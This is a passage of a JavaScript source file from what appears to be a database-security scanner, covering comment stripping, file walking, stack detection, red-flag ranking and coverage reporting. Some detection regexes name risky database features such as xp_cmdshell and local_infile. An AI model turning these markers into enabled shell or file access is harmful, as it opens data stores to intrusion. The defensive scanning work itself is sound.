        idx = end + 3;
      } else {
        const start = lineText.indexOf('<!--', idx);
        if (start < 0) {
          out += lineText.slice(idx);
          break;
        }
        out += lineText.slice(idx, start);
        inXmlComment = true;
        idx = start + 4;
      }
    }
    return out;
  });
}

function maskMultilineBlockComments(rawLines, ext = '.js') {
  let inBlock = false;
  let inBacktick = false;
  const supportsBacktick = BACKTICK_MULTILINE_EXTS.has(ext);
  const isSql = ext === '.sql';
  return rawLines.map((lineText) => {
    if (lineText.length > MAX_LINE_LENGTH) {
      if (inBlock) {
        const end = lineText.indexOf('*/');
        if (end >= 0) {
          inBlock = false;
          return lineText.slice(end + 2);
        }
        return '';
      }
      if (inBacktick && lineText.includes('`')) inBacktick = false;
      return lineText;
    }
    if (!inBlock && !inBacktick && !lineText.includes('/*') && !(supportsBacktick && lineText.includes('`'))) {
      return lineText;
    }
    const out = [];
    let quote = null;
    let verbatim = false;
    let escaped = false;
    for (let i = 0; i < lineText.length; i++) {
      const ch = lineText[i];
      if (inBlock) {
        if (ch === '*' && lineText[i + 1] === '/') {
          inBlock = false;
          out.push(' ');
          i++;
        }
        continue;
      }
      if (inBacktick) {
        out.push(ch);
        if (escaped) {
          escaped = false;
        } else if (ch === '\\' && ext !== '.go') {
          escaped = true;
        } else if (ch === '`') {
          inBacktick = false;
        }
        continue;
      }
      if (quote) {
        out.push(ch);
        if (isSql && quote === "'" && ch === "'" && lineText[i + 1] === "'") {
          out.push("'");
          i++;
          continue;
        }
        if (verbatim) {
          if (ch === '"' && lineText[i + 1] === '"') {
            out.push('"');
            i++;
          } else if (ch === '"') {
            quote = null;
            verbatim = false;
          }
          continue;
        }
        if (escaped) escaped = false;
        else if (ch === '\\' && !isSql) escaped = true;
        else if (ch === quote) quote = null;
        continue;
      }
      if (ch === '"') {
        quote = ch;
        verbatim =
          ext === '.cs' && (lineText[i - 1] === '@' || (lineText[i - 1] === '$' && lineText[i - 2] === '@'));
        out.push(ch);
        continue;
      }
      if (ch === '`' && !isSql) {
        if (supportsBacktick) inBacktick = true;
        else quote = ch;
        out.push(ch);
        continue;
      }
      if (ch === "'") {
        const isRustLifetime = ext === '.rs' && lineText[i + 1] !== '\\' && lineText[i + 2] !== "'";
        if (!isRustLifetime) quote = ch;
        out.push(ch);
        continue;
      }
      if (isSql && ch === '-' && lineText[i + 1] === '-') {
        out.push(lineText.slice(i));
        break;
      }
      if (!isSql && ch === '/' && lineText[i + 1] === '/') {
        out.push(lineText.slice(i));
        break;
      }
      if (ch === '/' && lineText[i + 1] === '*') {
        inBlock = true;
        out.push(' ');
        i++;
        continue;
      }
      out.push(ch);
    }
    return out.join('');
  });
}

function maskFileComments(rawLines, ext) {
  if (ext === '.xml') return maskXmlComments(rawLines);
  if (C_STYLE_COMMENT_EXTS.has(ext) || ext === '.sql') return maskMultilineBlockComments(rawLines, ext);
  return rawLines;
}

function stripDelimitedComment(text, openToken, closeToken) {
  if (!text.includes(openToken)) return text;
  let out = '';
  let pos = 0;
  while (pos < text.length) {
    const start = text.indexOf(openToken, pos);
    if (start < 0) {
      out += text.slice(pos);
      break;
    }
    out += text.slice(pos, start);
    const end = text.indexOf(closeToken, start + openToken.length);
    if (end < 0) break;
    out += ' ';
    pos = end + closeToken.length;
  }
  return out;
}

const JS_REGEX_PREV_KEYWORDS = new Set([
  'return', 'case', 'throw', 'typeof', 'void', 'delete', 'in', 'instanceof', 'new', 'of', 'yield', 'await', 'else', 'do',
]);

function readJsRegexLiteralEnd(src, startIdx, budgetRef = null) {
  if (startIdx + 1 >= src.length || src[startIdx + 1] === '/' || src[startIdx + 1] === '*') return -1;
  let j = startIdx + 1;
  let inClass = false;
  let escaped = false;
  while (j < src.length) {
    if (budgetRef) {
      if (budgetRef.remaining <= 0) return -1;
      budgetRef.remaining--;
    }
    const c = src[j];
    if (escaped) {
      escaped = false;
    } else if (c === '\\') {
      escaped = true;
    } else if (c === '[' && !inClass) {
      inClass = true;
    } else if (c === ']' && inClass) {
      inClass = false;
    } else if (c === '/' && !inClass) {
      let end = j + 1;
      while (end < src.length && /[a-z]/i.test(src[end])) end++;
      return end;
    }
    j++;
  }
  return -1;
}

function stripInlineComment(lineText, ext, base = '') {
  if (ext === '.bat' || ext === '.cmd') {
    const trimmed = lineText.trim();
    return trimmed.startsWith('::') || /^@?rem(?:\s|$)/i.test(trimmed) ? '' : lineText;
  }
  if (ext === '.xml') {
    return stripDelimitedComment(lineText, '<!--', '-->');
  }
  if (ext === '.sql') {
    if (!lineText.includes('--') && !lineText.includes('/*')) return lineText;
    const out = [];
    let quote = null;
    for (let i = 0; i < lineText.length; i++) {
      const ch = lineText[i];
      if (quote) {
        out.push(ch);
        if (quote === "'" && ch === "'" && lineText[i + 1] === "'") {
          out.push("'");
          i++;
        } else if (ch === quote) {
          quote = null;
        }
        continue;
      }
      if (ch === "'" || ch === '"') {
        quote = ch;
        out.push(ch);
        continue;
      }
      if (ch === '-' && lineText[i + 1] === '-') break;
      if (ch === '/' && lineText[i + 1] === '*') {
        const end = lineText.indexOf('*/', i + 2);
        if (end < 0) break;
        out.push(' ');
        i = end + 1;
        continue;
      }
      out.push(ch);
    }
    return out.join('');
  }

  if (HASH_COMMENT_EXTS.has(ext) || isEnvFile(base)) {
    // Redis/Valkey ACL user rules use `#<sha256>` password hashes; only full-line `#` is a comment there
    if (ext === '.acl' || (REDIS_CONF_RE.test(base) && /^\s*user\s+/i.test(lineText))) {
      return lineText.trimStart().startsWith('#') ? '' : lineText;
    }
    if (!lineText.includes('#') && !((ext === '.cnf' || ext === '.ini') && lineText.includes(';'))) return lineText;
    let quote = null;
    let escaped = false;
    for (let i = 0; i < lineText.length; i++) {
      const ch = lineText[i];
      if (quote) {
        if (escaped) escaped = false;
        else if (ch === '\\') escaped = true;
        else if (ch === quote) quote = null;
        continue;
      }
      if (ch === "'" || ch === '"') {
        quote = ch;
        continue;
      }
      if (ch === '#' && (i === 0 || /\s/.test(lineText[i - 1]))) return lineText.slice(0, i);
      if ((ext === '.cnf' || ext === '.ini') && ch === ';' && i === lineText.search(/\S/)) return '';
    }
    return lineText;
  }

  if (!C_STYLE_COMMENT_EXTS.has(ext)) return lineText;
  if (!lineText.includes('//') && !lineText.includes('/*')) return lineText;

  const out = [];
  let quote = null;
  let verbatim = false;
  let escaped = false;
  const supportsJsRegex =
    ext === '.ts' || ext === '.tsx' || ext === '.js' || ext === '.jsx' || ext === '.mjs' || ext === '.cjs' || ext === '.mts' || ext === '.cts';
  const isMarkupJsx = ext === '.jsx' || ext === '.tsx' || ext === '.vue' || ext === '.svelte' || ext === '.astro';
  let prevTokenType = 'op';
  const regexBudget = { remaining: lineText.length };
  for (let i = 0; i < lineText.length; i++) {
    const ch = lineText[i];
    if (quote) {
      out.push(ch);
      if (verbatim) {
        if (ch === '"' && lineText[i + 1] === '"') {
          out.push('"');
          i++;
        } else if (ch === '"') {
          quote = null;
          verbatim = false;
          prevTokenType = 'value';
        }
        continue;
      }
      if (escaped) escaped = false;
      else if (ch === '\\') escaped = true;
      else if (ch === quote) {
        quote = null;
        prevTokenType = 'value';
      }
      continue;
    }
    if (ch === '"') {
      quote = ch;
      verbatim =
        ext === '.cs' && (lineText[i - 1] === '@' || (lineText[i - 1] === '$' && lineText[i - 2] === '@'));
      out.push(ch);
      continue;
    }
    if (ch === '`') {
      quote = ch;
      out.push(ch);
      continue;
    }
    if (ch === "'") {
      const isRustLifetime = ext === '.rs' && lineText[i + 1] !== '\\' && lineText[i + 2] !== "'";
      if (!isRustLifetime) quote = ch;
      out.push(ch);
      continue;
    }
    if (ch === '/' && lineText[i + 1] === '/') break;
    if (ch === '/' && lineText[i + 1] === '*') {
      const end = lineText.indexOf('*/', i + 2);
      if (end < 0) break;
      out.push(' ');
      i = end + 1;
      continue;
    }
    if (supportsJsRegex && ch === '/' && prevTokenType === 'op' && !(isMarkupJsx && i > 0 && lineText[i - 1] === '<')) {
      const reEnd = readJsRegexLiteralEnd(lineText, i, regexBudget);
      if (reEnd > i) {
        out.push(lineText.slice(i, reEnd));
        i = reEnd - 1;
        prevTokenType = 'value';
        continue;
      }
    }
    if (supportsJsRegex && /[A-Za-z0-9_$]/.test(ch)) {
      let end = i + 1;
      while (end < lineText.length && /[A-Za-z0-9_$]/.test(lineText[end])) end++;
      const word = lineText.slice(i, end);
      out.push(word);
      prevTokenType = JS_REGEX_PREV_KEYWORDS.has(word) ? 'op' : 'value';
      i = end - 1;
      continue;
    }
    if (supportsJsRegex && !/\s/.test(ch)) {
      prevTokenType = ch === ')' || ch === ']' || ch === '}' ? 'value' : 'op';
    }
    out.push(ch);
  }
  return out.join('');
}

function isCommentLine(lineText, ext, base = '') {
  const trimmed = lineText.trim();
  if (!trimmed) return true;
  if (ext === '.bat' || ext === '.cmd') return trimmed.startsWith('::') || /^@?rem(?:\s|$)/i.test(trimmed);
  if (ext === '.xml') {
    return trimmed.startsWith('<!--') && !stripInlineComment(trimmed, ext, base).trim();
  }
  if (ext === '.sql') {
    if (trimmed.startsWith('--')) return true;
    if (trimmed.startsWith('/*')) return !stripInlineComment(trimmed, ext, base).trim();
    return false;
  }
  if (HASH_COMMENT_EXTS.has(ext) || isEnvFile(base)) {
    if (trimmed.startsWith('#')) return true;
    if ((ext === '.cnf' || ext === '.ini' || ext === '.properties') && trimmed.startsWith(';')) return true;
    if (ext === '.properties' && trimmed.startsWith('!')) return true;
    return false;
  }
  if (trimmed.startsWith('//')) return true;
  if (trimmed.startsWith('/*')) return !stripInlineComment(trimmed, ext, base).trim();
  return false;
}

function isTestOrFixturePath(posixRel, base) {
  return TEST_DIR_RE.test(posixRel) || TEST_FILE_RE.test(base);
}

function isRedFlagCandidateFile(ext, base) {
  return CODE_EXTS.has(ext) || isEnvFile(base);
}

function toPosixPath(p) {
  return p.split(path.sep).join('/');
}

function sanitizeOutputPath(p) {
  return String(p ?? '')
    .replace(/\x1b\[[0-9;?]*[ -/]*[@-~]/g, '')
    .replace(/\x1b\][^\x07\x1b]*(?:\x07|\x1b\\)/g, '')
    .replace(/[\x00-\x1f\x7f-\x9f\u00ad\u2028\u2029\p{Default_Ignorable_Code_Point}]/gu, '');
}

function isNonEmptyString(value) {
  return typeof value === 'string' && value.trim().length > 0;
}

const QUIET_IGNORE_DIRS = new Set(['.git', 'node_modules', '__pycache__', '.venv', 'venv', 'coverage']);
const MAX_COVERAGE_LIST = 50;
const COVERAGE_NOTE =
  'Empty entry_points/red_flags never prove absence of risk: directories, oversize files, truncated walks/lines, and languages listed here were NOT inspected by this guard. Review them manually or with another tool before reporting a clean result. A language listed here may be covered by another sevia guard (see --platform).';
const UNSCANNED_LANGUAGE_EXTS = {
  '.rb': 'Ruby',
  '.erb': 'Ruby (ERB)',
  '.cs': 'C#',
  '.cshtml': 'C# (Razor)',
  '.vb': 'Visual Basic',
  '.kt': 'Kotlin',
  '.kts': 'Kotlin',
  '.scala': 'Scala',
  '.groovy': 'Groovy',
  '.ex': 'Elixir',
  '.exs': 'Elixir',
  '.tf': 'Terraform',
  '.tfvars': 'Terraform',
  '.swift': 'Swift',
  '.dart': 'Dart',
  '.java': 'Java',
  '.go': 'Go',
  '.php': 'PHP',
  '.py': 'Python',
  '.rs': 'Rust',
  '.ts': 'TypeScript',
  '.tsx': 'TypeScript',
  '.mts': 'TypeScript',
  '.cts': 'TypeScript',
  '.js': 'JavaScript',
  '.jsx': 'JavaScript',
  '.mjs': 'JavaScript',
  '.cjs': 'JavaScript',
  '.vue': 'Vue',
  '.svelte': 'Svelte',
  '.astro': 'Astro',
  '.sh': 'Shell',
  '.bash': 'Shell',
  '.ps1': 'PowerShell',
  '.bat': 'Batch',
  '.cmd': 'Batch',
  '.c': 'C',
  '.cpp': 'C++',
};

function createCoverageTracker() {
  return { skippedDirs: [], skippedDirsTotal: 0, skippedFiles: [], skippedFilesTotal: 0, scannedFiles: 0 };
}

function recordSkippedDir(tracker, relPath, reason) {
  if (!tracker) return;
  tracker.skippedDirsTotal++;
  if (tracker.skippedDirs.length < MAX_COVERAGE_LIST) {
    tracker.skippedDirs.push({ path: sanitizeOutputPath(relPath), reason });
  }
}

function recordSkippedFile(tracker, relPath, reason) {
  if (!tracker) return;
  tracker.skippedFilesTotal++;
  if (tracker.skippedFiles.length < MAX_COVERAGE_LIST) {
    tracker.skippedFiles.push({ file: sanitizeOutputPath(relPath), reason });
  }
}

function classifyUnreadable(filePath) {
  try {
    return fs.statSync(filePath).size > MAX_FILE_BYTES ? 'oversize' : 'unreadable';
  } catch {
    return 'unreadable';
  }
}

function buildCoverageReport(tracker, allFiles, { filesTruncated = false, skippedOverlongLines = 0, rootDir = null } = {}) {
  const languages = new Map();
  for (const file of allFiles) {
    const ext = path.extname(file).toLowerCase();
    const language = UNSCANNED_LANGUAGE_EXTS[ext];
    if (!language || CODE_EXTS.has(ext)) continue;
    const entry = languages.get(language) || { language, extensions: new Set(), files: 0, directories: new Set() };
    entry.extensions.add(ext);
    entry.files++;
    if (rootDir) {
      const dirRel = toPosixPath(path.dirname(path.relative(rootDir, file)));
      entry.directories.add(sanitizeOutputPath(dirRel || '.'));
    }
    languages.set(language, entry);
  }
  const unscannedLanguages = [...languages.values()]
    .map((e) => ({
      language: e.language,
      extensions: [...e.extensions].sort(),
      files: e.files,
      directories: [...e.directories].sort().slice(0, 10),
    }))
    .sort((a, b) => b.files - a.files || a.language.localeCompare(b.language));
  return {
    complete:
      tracker.skippedDirsTotal === 0 &&
      tracker.skippedFilesTotal === 0 &&
      unscannedLanguages.length === 0 &&
      !filesTruncated &&
      skippedOverlongLines === 0,
    files_walked: allFiles.length,
    files_pattern_scanned: tracker.scannedFiles,
    files_truncated: Boolean(filesTruncated),
    skipped_overlong_lines: skippedOverlongLines,
    skipped_dirs_total: tracker.skippedDirsTotal,
    skipped_dirs: tracker.skippedDirs,
    skipped_files_total: tracker.skippedFilesTotal,
    skipped_files: tracker.skippedFiles,
    unscanned_languages: unscannedLanguages,
    note: COVERAGE_NOTE,
  };
}

function walkFiles(rootDir, maxFiles = DEFAULT_MAX_FILES, tracker = null) {
  const files = [];
  let truncated = false;
  const unlimited = maxFiles === 0;
  function walk(dir) {
    if (truncated) return;
    let entries;
    try {
      entries = fs.readdirSync(dir, { withFileTypes: true });
    } catch {
      const relPosix = dir === rootDir ? '.' : toPosixPath(path.relative(rootDir, dir));
      recordSkippedDir(tracker, relPosix, 'unreadable');
      return;
    }
    const isProjectRoot = dir === rootDir || entries.some((e) => isProjectManifestEntry(e));
    for (const entry of entries) {
      if (truncated) return;
      const fullPath = path.join(dir, entry.name);
      if (entry.isDirectory()) {
        const relPosix = toPosixPath(path.relative(rootDir, fullPath));
        if (IGNORE_DIRS.has(entry.name)) {
          if (!QUIET_IGNORE_DIRS.has(entry.name)) {
            recordSkippedDir(tracker, relPosix, 'ignored_dir');
          }
          continue;
        }
        if (isProjectRoot && BUILD_OUTPUT_DIRS.has(entry.name)) {
          recordSkippedDir(tracker, relPosix, 'ignored_dir');
          continue;
        }
        if (INSTALLED_SKILLS_DIR_RE.test(relPosix)) {
          recordSkippedDir(tracker, relPosix, 'installed_skills_dir');
          continue;
        }
        walk(fullPath);
      } else if (entry.isSymbolicLink()) {
        const relPosix = toPosixPath(path.relative(rootDir, fullPath));
        recordSkippedFile(tracker, relPosix, 'symlink');
      } else if (entry.isFile()) {
        if (!unlimited && files.length >= maxFiles) {
          truncated = true;
          return;
        }
        files.push(fullPath);
      }
    }
  }
  walk(rootDir);
  return { files, truncated };
}

function safeReadText(filePath) {
  try {
    const stat = fs.statSync(filePath);
    if (stat.size > MAX_FILE_BYTES) return null;
    return fs.readFileSync(filePath, 'utf8');
  } catch {
    return null;
  }
}

function getCachedText(filePath, fileCache) {
  if (fileCache.has(filePath)) return fileCache.get(filePath);
  const raw = safeReadText(filePath);
  if (raw !== null) fileCache.set(filePath, raw);
  return raw;
}

function detectStacks(files, fileCache, resolvedRoot) {
  const stacks = new Set();
  for (const full of files) {
    const base = path.basename(full);
    const ext = path.extname(full).toLowerCase();
    const rel = toPosixPath(path.relative(resolvedRoot, full));
    if (PG_HBA_FILE_RE.test(base) || PG_CONF_FILE_RE.test(base)) stacks.add('postgresql');
    if (PGBOUNCER_CONF_RE.test(base)) {
      stacks.add('postgresql');
      stacks.add('migrations_orm');
    }
    if (MYSQL_CONF_RE.test(base)) stacks.add('mysql');
    if (REDIS_CONF_RE.test(base) || ext === '.acl') stacks.add('redis');
    if (MONGO_CONF_RE.test(base)) stacks.add('mongodb');
    if (SEARCH_CONF_RE.test(base)) stacks.add('search_vector');
    if (
      base === 'schema.prisma' ||
      DRIZZLE_CONF_RE.test(base) ||
      base === 'alembic.ini' ||
      base === 'flyway.conf' ||
      base === 'liquibase.properties' ||
      MIGRATION_DIR_RE.test(rel)
    ) {
      stacks.add('migrations_orm');
    }
    if (base === 'dbt_project.yml' || base === 'dbt_project.yaml') {
      stacks.add('warehouses_streaming');
    }
    if (!isRedFlagCandidateFile(ext, base)) continue;
    const raw = getCachedText(full, fileCache);
    if (!raw) continue;
    if (/\b(?:ROW\s+LEVEL\s+SECURITY|SECURITY\s+DEFINER|pg_catalog|pgaudit|set_config|pgp_sym_|pgvector|psycopg)\b|postgres(?:ql)?:\/\//i.test(raw)) {
      stacks.add('postgresql');
    }
    if (/\b(?:local[_-]infile|secure[_-]file[_-]priv|mysql2?|mariadb|xp_cmdshell|sp_configure)\b|mysql:\/\//i.test(raw)) {
      stacks.add('mysql');
    }
    if (/\b(?:protected-mode|ioredis|go-redis|valkey)\b|rediss?:\/\//i.test(raw)) {
      stacks.add('redis');
    }
    if (/\b(?:javascriptEnabled|autoEncryption|keyVaultNamespace|pymongo|mongoose)\b|mongodb(?:\+srv)?:\/\//i.test(raw)) {
      stacks.add('mongodb');
    }
    if (/\b(?:xpack\.security|plugins\.security|QdrantClient|Pinecone|weaviate|milvus|chromadb)\b/i.test(raw)) {
      stacks.add('search_vector');
    }
    if (/\b(?:prisma|drizzle-orm|typeorm|sqlalchemy|alembic|flyway|liquibase|pool_mode\s*=)\b/i.test(raw)) {
      stacks.add('migrations_orm');
    }
    if (/\b(?:snowflake|bigquery|databricks|unity_catalog|redshift|pyiceberg|iceberg|delta[_-]lake|delta-spark|kafkajs|confluent[_-]kafka|kafka-python|allow\.everyone\.if\.no\.acl\.found|KAFKA_(?:CFG_)?ALLOW_EVERYONE_IF_NO_ACL_FOUND|KAFKA_(?:CFG_)?(?:ADVERTISED_)?LISTENERS|schema[_-]registry|amqplib|rabbitmq|jetstream|clickhouse|dynamodb|LeadingKeys|MASKING\s+POLICY|ROW\s+ACCESS\s+POLICY|expire_snapshots|google-cloud-dlp|presidio)\b|amqps?:\/\//i.test(raw)) {
      stacks.add('warehouses_streaming');
    }
    if (/\b(?:consent_ledger|retention_expires_at|expireAfterSeconds|DataDeletionRequested|subject_encryption_keys|erasure_receipts|UU\s*PDP|GDPR|right_to_erasure|crypto[_-]shred)\b/i.test(raw)) {
      stacks.add('privacy_pii');
    }
  }
  return [...stacks].sort();
}

function isDataManifest(base, posixRel) {
  if (
    PG_HBA_FILE_RE.test(base) ||
    PG_CONF_FILE_RE.test(base) ||
    PGBOUNCER_CONF_RE.test(base) ||
    MYSQL_CONF_RE.test(base) ||
    REDIS_CONF_RE.test(base) ||
    MONGO_CONF_RE.test(base) ||
    SEARCH_CONF_RE.test(base) ||
    DRIZZLE_CONF_RE.test(base) ||
    base === 'schema.prisma' ||
    base === 'alembic.ini' ||
    base === 'flyway.conf' ||
    base === 'liquibase.properties' ||
    base === 'dbt_project.yml' ||
    base === 'dbt_project.yaml' ||
    base.endsWith('.acl') ||
    base.endsWith('.sql') ||
    MIGRATION_DIR_RE.test(posixRel)
  ) {
    return true;
  }
  return false;
}

const HIGH_PRIORITY_ENTRY_CATEGORIES = new Set([
  'data_manifest_or_config',
  'committed_credential_file',
  'sql_schema_auth_rls',
  'nosql_cache_search_config',
  'db_tls_crypto_backup',
]);

function selectPrioritizedEntries(entryPoints, maxEntries) {
  const buckets = [new Map(), new Map()];
  for (const ep of entryPoints) {
    const priority = ep.categories.some((c) => HIGH_PRIORITY_ENTRY_CATEGORIES.has(c)) ? 0 : 1;
    const bucket = buckets[priority];
    if (!bucket.has(ep.file)) bucket.set(ep.file, []);
    bucket.get(ep.file).push(ep);
  }
  const selected = [];
  for (const byFile of buckets) {
    if (selected.length >= maxEntries) break;
    const queues = [...byFile.values()];
    let cursor = 0;
    let progressed = true;
    while (selected.length < maxEntries && progressed) {
      progressed = false;
      for (const q of queues) {
        if (cursor < q.length) {
          selected.push(q[cursor]);
          progressed = true;
          if (selected.length >= maxEntries) break;
        }
      }
      cursor++;
    }
  }
  return selected;
}

const HIGH_PRIORITY_RED_FLAG_RULES = new Set(['DAT-01', 'DAT-03', 'DAT-05', 'DAT-09']);
const HIGH_PRIORITY_RED_FLAG_IDS = new Set([
  'celery_pickle_serializer',
  'mongo_auth_disabled',
  'elasticsearch_security_disabled',
  'kafka_allow_everyone_no_acl_or_plaintext_all',
]);
const LOW_PRIORITY_RED_FLAG_IDS = new Set(['orm_prod_query_logging', 'console_log_sensitive_field']);

function getRedFlagPriority(rf) {
  if (LOW_PRIORITY_RED_FLAG_IDS.has(rf.id)) return 2;
  if (HIGH_PRIORITY_RED_FLAG_RULES.has(rf.rule) || HIGH_PRIORITY_RED_FLAG_IDS.has(rf.id)) return 0;
  return 1;
}

function selectPrioritizedRedFlags(redFlags, maxRedFlags) {
  const tiers = [new Map(), new Map(), new Map()];
  for (const rf of redFlags) {
    const tierIdx = getRedFlagPriority(rf);
    const key = `${rf.rule || ''}/${rf.id || ''}`;
    const bucket = tiers[tierIdx];
    if (!bucket.has(key)) bucket.set(key, []);
    bucket.get(key).push(rf);
  }
  const tierQueues = tiers.map((bucket) =>
    [...bucket.entries()]
      .sort((a, b) => (a[0] < b[0] ? -1 : a[0] > b[0] ? 1 : 0))
      .map(([, items]) => items)
  );
  const selected = [];
  const cursors = tierQueues.map((qs) => qs.map(() => 0));
  for (let t = 0; t <= 1 && selected.length < maxRedFlags; t++) {
    for (let qi = 0; qi < tierQueues[t].length && selected.length < maxRedFlags; qi++) {
      const q = tierQueues[t][qi];
      if (cursors[t][qi] < q.length) {
        selected.push(q[cursors[t][qi]++]);
      }
    }
  }
  for (let t = 0; t < tierQueues.length && selected.length < maxRedFlags; t++) {
    const qs = tierQueues[t];
    let progressed = true;
    while (selected.length < maxRedFlags && progressed) {
      progressed = false;
      for (let qi = 0; qi < qs.length; qi++) {
        if (cursors[t][qi] < qs[qi].length) {
          selected.push(qs[qi][cursors[t][qi]++]);
          progressed = true;
          if (selected.length >= maxRedFlags) break;
        }
      }
    }
  }
  return selected;
}

function computeRecommendedResources(stacks) {
  const rec = [];
  const add = (p) => {
    if (!rec.includes(p)) rec.push(p);
  };
  if (stacks.includes('postgresql') || stacks.includes('mysql')) {
    add('resources/01-postgresql-mysql-hardening.md');
    add('resources/03-encryption-backups-audit.md');
  }
  if (stacks.includes('redis') || stacks.includes('mongodb') || stacks.includes('search_vector')) {
    add('resources/02-nosql-cache-vector-security.md');
    add('resources/03-encryption-backups-audit.md');
  }
  if (stacks.includes('migrations_orm')) {
    add('resources/stacks/migrations-orm-pools.md');
  }
  if (stacks.includes('warehouses_streaming')) {
    add('resources/stacks/warehouses-streaming-dlp.md');
  }
  if (stacks.includes('privacy_pii')) {
    add('resources/domains/privacy-by-code-pdp-gdpr.md');
  }
  return rec;
}

const DIAGNOSTIC_CALL_EXTS = new Set([
  '.ts',
  '.tsx',
  '.js',
  '.jsx',
  '.mjs',
  '.cjs',
  '.mts',
  '.cts',
  '.vue',
  '.svelte',
  '.astro',
  '.py',
  '.go',
  '.rs',
  '.java',
  '.kt',
  '.kts',
  '.swift',
  '.m',
  '.mm',
  '.dart',
  '.cs',
  '.php',
  '.c',
  '.cc',
  '.cpp',
  '.h',
  '.hpp',
]);

const DIAGNOSTIC_CALL_RE =
  /(?:\b(?:throw\s+new\s+(?:[A-Za-z_][A-Za-z0-9_$.\\]*\.)?[A-Za-z_][A-Za-z0-9_]*(?:Error|Exception)|raise\s+(?:[A-Za-z_][A-Za-z0-9_.]*\.)?[A-Za-z_][A-Za-z0-9_]*(?:Error|Exception)|new\s+(?:[A-Za-z_][A-Za-z0-9_$.\\]*\.)?[A-Za-z_][A-Za-z0-9_]*(?:Error|Exception)|(?:Error|Exception|TypeError|RangeError|SyntaxError|ReferenceError|URIError|EvalError|AggregateError|AssertionError|SecurityException|IllegalArgumentException|IllegalStateException|RuntimeException|InvalidOperationException|ArgumentException|ValueError|RuntimeError|PermissionError)|console\.(?:log|info|warn|error|debug|trace|assert)|(?:logger|log|logging)\.(?:log|info|warn|warning|error|debug|trace|fatal|critical|panic|print|println|printf)|fmt\.(?:Errorf|Print|Println|Printf)|errors\.(?:New|Errorf)|Log\.(?:v|d|i|w|e|wtf)|os_log|NSLog|debugPrint)|(?:\b(?:panic|eprintln|println|anyhow|bail)!))\s*\(/g;

const JS_REGEX_PREFIX_CHARS = new Set([
  '(', ',', '=', ':', '[', '!', '&', '|', '?', '{', '}', ';', '~', '^', '+', '-', '*', '%', '<', '>',
]);
const JS_REGEX_PREFIX_KEYWORDS = new Set([
  'return', 'case', 'throw', 'in', 'of', 'typeof', 'void', 'delete', 'await', 'yield', 'else', 'do', 'new',
]);

function canStartJsRegexLiteral(lineText, slashIdx, ext) {
  if (slashIdx + 1 >= lineText.length) return false;
  const next = lineText[slashIdx + 1];
  if (next === '/' || next === '*') return false;
  const isJsx = ext === '.jsx' || ext === '.tsx' || ext === '.vue' || ext === '.svelte' || ext === '.astro';
  let prev = slashIdx - 1;
  while (prev >= 0 && (lineText[prev] === ' ' || lineText[prev] === '\t')) prev--;
  if (prev < 0) return true;
  const prevCh = lineText[prev];
  if (isJsx && prevCh === '<' && prev === slashIdx - 1) return false;
  if (isJsx && next === '>' && prevCh === '}') return false;
  if (prevCh === '+' && prev > 0 && lineText[prev - 1] === '+') return false;
  if (prevCh === '-' && prev > 0 && lineText[prev - 1] === '-') return false;
  if (JS_REGEX_PREFIX_CHARS.has(prevCh)) return true;
  if (/[A-Za-z0-9_$]/.test(prevCh)) {
    let start = prev;
    while (start > 0 && prev - start < 12 && /[A-Za-z0-9_$]/.test(lineText[start - 1])) start--;
    const word = lineText.slice(start, prev + 1);
    if (!JS_REGEX_PREFIX_KEYWORDS.has(word)) return false;
    let beforeWord = start - 1;
    while (beforeWord >= 0 && (lineText[beforeWord] === ' ' || lineText[beforeWord] === '\t')) beforeWord--;
    if (beforeWord >= 0 && lineText[beforeWord] === '.') return false;
    return true;
  }
  return false;
}

function skipJsRegexLiteral(lineText, pos, ext, budgetRef) {
  if (budgetRef.remaining <= 0 || !canStartJsRegexLiteral(lineText, pos, ext)) return -1;
  let j = pos + 1;
  let inClass = false;
  while (j < lineText.length && budgetRef.remaining > 0) {
    budgetRef.remaining--;
    const c = lineText[j];
    if (c === '\\' && j + 1 < lineText.length) {
      j += 2;
      continue;
    }
    if (c === '[' && !inClass) {
      inClass = true;
      j++;
      continue;
    }
    if (c === ']' && inClass) {
      inClass = false;
      j++;
      continue;
    }
    if (c === '/' && !inClass) {
      j++;
      while (j < lineText.length && /[A-Za-z]/.test(lineText[j])) j++;
      return j;
    }
    j++;
  }
  return -1;
}

function maskDiagnosticLines(codeLines, ext = '.js') {
  if (!Array.isArray(codeLines) || codeLines.length === 0) return codeLines;
  if (ext === '.tf' || ext === '.hcl') {
    return codeLines.map((lineText) => {
      if (!lineText || lineText.length > MAX_LINE_LENGTH || !/\berror_message\s*=/.test(lineText)) return lineText;
      return lineText.replace(
        /(\berror_message\s*=\s*)"((?:[^"\\]|\\.)*)"/g,
        (_m, prefix, inner) => `${prefix}"${' '.repeat(inner.length)}"`
      );
    });
  }
  if (!DIAGNOSTIC_CALL_EXTS.has(ext)) return codeLines;

  const isJs =
    ext === '.ts' ||
    ext === '.tsx' ||
    ext === '.js' ||
    ext === '.jsx' ||
    ext === '.mjs' ||
    ext === '.cjs' ||
    ext === '.mts' ||
    ext === '.cts' ||
    ext === '.vue' ||
    ext === '.svelte' ||
    ext === '.astro';
  const isRust = ext === '.rs';
  const isGo = ext === '.go';
  const isPy = ext === '.py';
  const isAtString = ext === '.cs' || ext === '.m' || ext === '.mm';
  const MAX_DIAG_SPAN_LINES = 8;

  let diagDepth = 0;
  let spanRemaining = 0;
  let inBacktick = false;
  let interpDepth = 0;
  let interpQuote = null;
  let interpEsc = false;

  return codeLines.map((lineText) => {
    if (!lineText || lineText.length > MAX_LINE_LENGTH) {
      if (diagDepth > 0 && --spanRemaining <= 0) {
        diagDepth = 0;
        inBacktick = false;
        interpDepth = 0;
        interpQuote = null;
        interpEsc = false;
      }
      return lineText;
    }
    if (diagDepth === 0) {
      DIAGNOSTIC_CALL_RE.lastIndex = 0;
      if (!DIAGNOSTIC_CALL_RE.test(lineText)) return lineText;
    }

    const chars = lineText.split('');
    let i = 0;
    const regexBudget = { remaining: lineText.length };

    const scanDiagRange = (startIdx) => {
      let pos = startIdx;
      while (pos < lineText.length && diagDepth > 0) {
        const ch = lineText[pos];
        if (inBacktick) {
          if (interpDepth > 0) {
            if (interpQuote) {
              if (interpEsc) interpEsc = false;
              else if (ch === '\\') interpEsc = true;
              else if (ch === interpQuote) interpQuote = null;
              pos++;
              continue;
            }
            if (ch === "'" || ch === '"') {
              interpQuote = ch;
              pos++;
              continue;
            }
            if (isJs && ch === '/') {
              const rxEnd = skipJsRegexLiteral(lineText, pos, ext, regexBudget);
              if (rxEnd > pos) {
                pos = rxEnd;
                continue;
              }
            }
            if (ch === '{') interpDepth++;
            else if (ch === '}') {
              interpDepth--;
